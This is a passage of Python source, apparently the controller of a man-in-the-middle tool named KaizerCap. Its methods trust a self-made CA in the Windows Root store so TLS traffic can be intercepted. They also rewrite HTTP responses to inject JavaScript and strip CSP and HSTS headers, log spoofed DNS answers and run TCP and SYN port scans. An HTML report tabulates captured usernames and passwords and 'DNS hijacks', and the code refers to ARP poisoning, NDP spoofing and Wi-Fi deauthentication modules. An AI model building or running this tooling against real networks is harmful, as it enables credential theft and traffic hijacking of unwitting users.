                dns.unexempt(self._redirect_exempt)
                self._redirect_exempt = ""
            self.bus.emit(K.RULE, {"dns": dns.snapshot()})
        if changed:
            self.bus.emit(K.STATE, {"running": False, "what": "https"})
            try:
                self.bus.emit(K.RULE, {"redirect": self.redirect_status()})
            except Exception:
                pass

    def https_status(self) -> dict[str, Any]:
        if self.tls_proxy is not None:
            return self.tls_proxy.describe()
        ca = tlsproxy.CertAuthority()
        return {
            "active": False, "running": False, "hits": 0, "tls_hits": 0,
            "http_hits": 0, "passed": 0, "observed": 0, "errors": 0,
            "last_error": "", "last_host": "", "last_client": "",
            "ca_cert": ca.ca_cert_path,
            "ca_available": tlsproxy.HAVE_CRYPTOGRAPHY,
            "https_port": 0, "http_port": 0, "redirect_url": self.redirect_url,
        }

    def ensure_ca(self) -> tuple[bool, str]:
        """Create the local CA if needed; returns (ok, path or reason)."""
        if self.tls_proxy is None:
            self.tls_proxy = tlsproxy.TLSProxy(
                self.bus, redirect_url=self.redirect_url,
                our_ip=self.info.ip if self.info else "",
                http_port=self.http_port, https_port=self.https_port,
                on_request=self._on_https_request,
            )
        return self.tls_proxy.ensure_ca()

    def trust_ca(self, trust: bool = True) -> tuple[bool, str]:
        """Install (or remove) the local CA in this Windows user's Root store.

        Only affects the current PC/user - other devices still need the CA
        copied and trusted by hand. The browser may need a restart.
        """
        if not util.is_windows():
            ok, path = self.ensure_ca()
            return False, f"trust {path} in your system certificate store manually"
        if trust:
            ok, path = self.ensure_ca()
            if not ok:
                return False, path
            args = ["certutil", "-user", "-f", "-addstore", "Root", path]
        else:
            args = ["certutil", "-user", "-delstore", "Root", "KaizerCap Local CA"]
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        try:
            proc = subprocess.run(args, capture_output=True, text=True,
                                  timeout=30, creationflags=flags)
        except Exception as exc:
            return False, str(exc)
        if proc.returncode == 0:
            if trust:
                return True, ("KaizerCap CA trusted for this Windows user - "
                              "restart the browser to drop the warning")
            return True, "KaizerCap CA removed from this Windows user's trust store"
        detail = (proc.stderr or proc.stdout or "").strip().splitlines()
        return False, detail[-1] if detail else f"certutil exited {proc.returncode}"

    def _on_https_request(self, *, client: str, host: str, path: str,
                          method: str = "", user_agent: str = "",
                          sni: str = "", proto: str = "HTTPS") -> None:
        if not host:
            return
        try:
            self.web.note_request(client=client, host=host, path=path,
                                  method=method, proto=proto,
                                  user_agent=user_agent)
        except Exception:
            pass

    def redirect_status(self) -> dict[str, Any]:
        if not self.forwarder:
            base: dict[str, Any] = {"active": False, "url": "", "host": "", "hits": 0}
        else:
            base = self.forwarder.redirect_summary()
        base["https"] = self.https_status()
        return base

    def configure_http(self, enabled: bool, js: str = "", replace_from: str = "",
                       replace_to: str = "", strip_csp: bool = True,
                       strip_hsts: bool = True) -> None:
        if not self.forwarder:
            return
        h = self.forwarder.http
        h.enabled = enabled
        h.inject_js = js or ""
        h.replace_text = replace_from or ""
        h.replace_with = replace_to or ""
        h.strip_csp = strip_csp
        h.strip_hsts = strip_hsts
        self.bus.log(f"HTTP rewrite {'enabled' if enabled else 'disabled'}"
                     + (f" (inject {len(js)} bytes)" if js else ""), "warn" if enabled else "info")
        self.bus.emit(K.RULE, {"http": {"enabled": enabled, "js": js}})

    def _on_dns(self, qname: str, src: str, spoofed: str | None) -> None:
        entry = {"time": util.fmt_ts(), "query": qname, "src": src, "spoofed_to": spoofed}
        with self._lock:
            self.dns_log.append(entry)
            if len(self.dns_log) > 5000:
                del self.dns_log[:-5000]
            if spoofed:
                self.stats.dns_hits += 1
        if self.caplets is not None:
            try:
                self.caplets.dispatch_dns(entry)
            except Exception:
                pass
        self.bus.emit(K.DNS, entry)

    # ------------------------------------------------------------------ #
    # scanning
    # ------------------------------------------------------------------ #
    def scan_ports(self, host: str, port_spec: str = "top100", workers: int = 200,
                   timeout: float = 0.7, grab_banner: bool = True,
                   on_done: Callable[[list[dict[str, Any]]], None] | None = None) -> None:
        ports = scanner.parse_port_spec(port_spec)
        stop = threading.Event()
        self.bus.emit(K.STATE, {"running": True, "what": "portscan"})
        self.bus.log(f"scanning {host}: {len(ports)} ports", "info")

        def work() -> None:
            results: list[dict[str, Any]] = []

            def on_result(res: scanner.PortResult) -> None:
                d = res.to_dict()
                results.append(d)
                self.bus.emit(K.SCAN, d)
                h = self.table.get(host)
                if h:
                    h.open_ports = sorted({p["port"] for p in results})
                    self.bus.emit(K.HOST, h.to_dict())

            scanner.tcp_connect_scan(host, ports, workers=workers, timeout=timeout,
                                     stop=stop, on_result=on_result,
                                     grab_banner=grab_banner)
            results.sort(key=lambda r: r["port"])
            self.scan_results[host] = results
            self.bus.emit(K.STATE, {"running": False, "what": "portscan"})
            self.bus.log(f"port scan {host} done: {len(results)} open", "info")
            if on_done:
                try:
                    on_done(results)
                except Exception:
                    pass

        threading.Thread(target=work, name=f"scan-{host}", daemon=True).start()

    def syn_scan_host(self, host: str, port_spec: str = "top100", timeout: float = 2.0) -> None:
        if not self.info:
            return
        ports = scanner.parse_port_spec(port_spec)

        def work() -> None:
            res = scanner.syn_scan_host(host, ports, self.info.key, timeout=timeout, retries=1)
            out = []
            for r in res:
                d = {"host": r.host, "port": r.port, "state": r.state,
                     "service": scanner.PORT_SERVICES.get(r.port, ""),
                     "banner": f"ttl={r.ttl} win={r.window} {r.os_hint}".strip()}
                out.append(d)
                self.bus.emit(K.SCAN, d)
            self.scan_results[host] = out
            self.bus.log(f"SYN scan {host}: {sum(1 for r in res if r.state == 'open')} open", "info")

        threading.Thread(target=work, name=f"synscan-{host}", daemon=True).start()

    # ------------------------------------------------------------------ #
    # stats / reporting
    # ------------------------------------------------------------------ #
    def snapshot(self) -> dict[str, Any]:
        cap = self.capture.snapshot() if self.capture else {}
        fwd = self.forwarder.describe() if self.forwarder else {}
        poi = self.poisoner.describe() if self.poisoner else {}
        return {
            "iface": self.info.to_dict() if self.info else {},
            "capture": cap,
            "forward": fwd,
            "poison": poi,
            "ndp": self.ndp_spoofer.describe() if self.ndp_spoofer else {},
            "wifi": {
                "deauth": self.wifi_deauther.describe() if self.wifi_deauther else {},
                "monitor": dict(self.wifi_monitor.stats) if self.wifi_monitor else {},
            },
            "caplets": sorted(self.caplets.caplets) if self.caplets else [],
            "hosts": self.table.count(),
            "creds": len(self.harvester.all()),
            "sites": self.web.count(),
            "web_counts": self.web.counts(),
            "proto_counts": dict(self.proto_counts),
            "dns_hits": self.stats.dns_hits,
            "redirect": fwd.get("redirect", {}) if fwd else {},
            "https": self.https_status(),
            "uptime": time.time() - self.stats.started,
            "mitm": bool(self.poisoner and self.poisoner.running),
            "capturing": bool(self.capture and self.capture.running),
        }

    def export_pcap(self, path: str, limit: int = 0) -> tuple[bool, str]:
        packets = [p for p, _ in self.packets_snapshot()]
        if not packets:
            return False, "no packets captured"
        try:
            from scapy.utils import wrpcap
            if limit:
                packets = packets[-limit:]
            wrpcap(path, packets)
            return True, path
        except Exception as exc:
            return False, str(exc)

    def export_report(self, path: str) -> tuple[bool, str]:
        try:
            html_text = self.build_report()
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(html_text)
            return True, path
        except Exception as exc:
            return False, str(exc)

    def build_report(self) -> str:
        esc = html.escape
        info = self.info
        rows_hosts = []
        for h in self.table.all():
            ports = ", ".join(str(p) for p in h.open_ports) or "-"
            rows_hosts.append(
                f"<tr><td>{esc(h.ip)}</td><td>{esc(h.mac or '-')}</td>"
                f"<td>{esc(h.vendor or '-')}</td><td>{esc(h.hostname or '-')}</td>"
                f"<td>{esc(h.os_guess or '-')}</td><td>{esc(ports)}</td>"
                f"<td>{h.packets}</td><td>{'gw' if h.is_gateway else ''}</td></tr>"
            )
        rows_creds = []
        for c in self.harvester.all():
            rows_creds.append(
                f"<tr><td>{esc(util.fmt_ts(c.ts))}</td>"
                f"<td>{esc(c.proto)}</td><td>{esc(c.src)}</td><td>{esc(c.dst)}</td>"
                f"<td>{esc(c.username or '-')}</td><td>{esc(c.password or '-')}</td>"
                f"<td>{esc(c.extra or '-')}</td></tr>"
            )
        rows_dns = []
        for d in self.dns_log[-2000:]:
            if not d.get("spoofed_to"):
                continue
            rows_dns.append(f"<tr><td>{esc(d['time'])}</td><td>{esc(d['src'])}</td>"
                            f"<td>{esc(d['query'])}</td><td>{esc(d['spoofed_to'])}</td></tr>")
        st = self.snapshot()
        return f"""<!doctype html>
<html><head><meta charset="utf-8"><title>KaizerCap report</title>
<style>
body{{background:#0f1115;color:#d7dde5;font:14px/1.5 system-ui,sans-serif;margin:32px}}
h1{{color:#4ea1ff;margin:0 0 4px}} h2{{color:#2ee6a8;margin-top:32px}}
.sub{{color:#7d8896;margin-bottom:24px}}
table{{border-collapse:collapse;width:100%;margin-top:8px}}
th,td{{border-bottom:1px solid #232a33;padding:6px 10px;text-align:left;font-size:13px}}
th{{color:#8fa0b3;text-transform:uppercase;font-size:11px;letter-spacing:.06em}}
code{{background:#1a1f27;padding:2px 6px;border-radius:4px}}
.grid{{display:flex;gap:12px;flex-wrap:wrap;margin:12px 0}}
.card{{background:#151a21;border:1px solid #232a33;border-radius:10px;padding:12px 18px;min-width:150px}}
.card b{{display:block;font-size:22px;color:#d7dde5}}
</style></head><body>
<h1>KaizerCap</h1>
<div class="sub">{esc(util.fmt_dt())} &middot; {esc(info.name if info else 'no interface')} &middot; {esc(info.ip if info else '')} &middot; gateway {esc(info.gateway if info else '-')}</div>
<div class="grid">
<div class="card"><b>{st['hosts']}</b>hosts</div>
<div class="card"><b>{len(self.harvester.all())}</b>credentials</div>
<div class="card"><b>{self.stats.dns_hits}</b>DNS hijacks</div>
<div class="card"><b>{st['capture'].get('packets', 0)}</b>packets</div>
<div class="card"><b>{util.human_bytes(st['capture'].get('bytes', 0))}</b>captured</div>
</div>
<h2>Hosts</h2>
<table><tr><th>IP</th><th>MAC</th><th>Vendor</th><th>Hostname</th><th>OS guess</th><th>Open ports</th><th>Packets</th><th></th></tr>
{''.join(rows_hosts) or '<tr><td colspan=8>none</td></tr>'}</table>
<h2>Credentials</h2>
<table><tr><th>Time</th><th>Proto</th><th>Source</th><th>Destination</th><th>User</th><th>Password</th><th>Extra</th></tr>
{''.join(rows_creds) or '<tr><td colspan=7>none</td></tr>'}</table>
<h2>DNS hijacks</h2>
<table><tr><th>Time</th><th>Client</th><th>Query</th><th>Answer</th></tr>
{''.join(rows_dns) or '<tr><td colspan=4>none</td></tr>'}</table>
</body></html>"""

    # ------------------------------------------------------------------ #
    # teardown
    # ------------------------------------------------------------------ #
    def shutdown(self) -> None:
        self._stop.set()
        try:
            if self.poisoner:
                self.poisoner.stop(restore=True)
        except Exception:
            pass
        try:
            if self.ndp_spoofer:
                self.ndp_spoofer.stop()
        except Exception:
            pass
        try:
            if self.wifi_deauther:
                self.wifi_deauther.stop()
        except Exception:
            pass
        try:
            if self.wifi_monitor:
                self.wifi_monitor.stop()
        except Exception:
            pass
        try:
            if self.tls_proxy:
                self.tls_proxy.stop()
        except Exception:
            pass
        try:
            if self.capture:
                self.capture.stop()
        except Exception:
            pass
        try:
            if self.forwarder:
                self.forwarder.stop()
        except Exception:
            pass
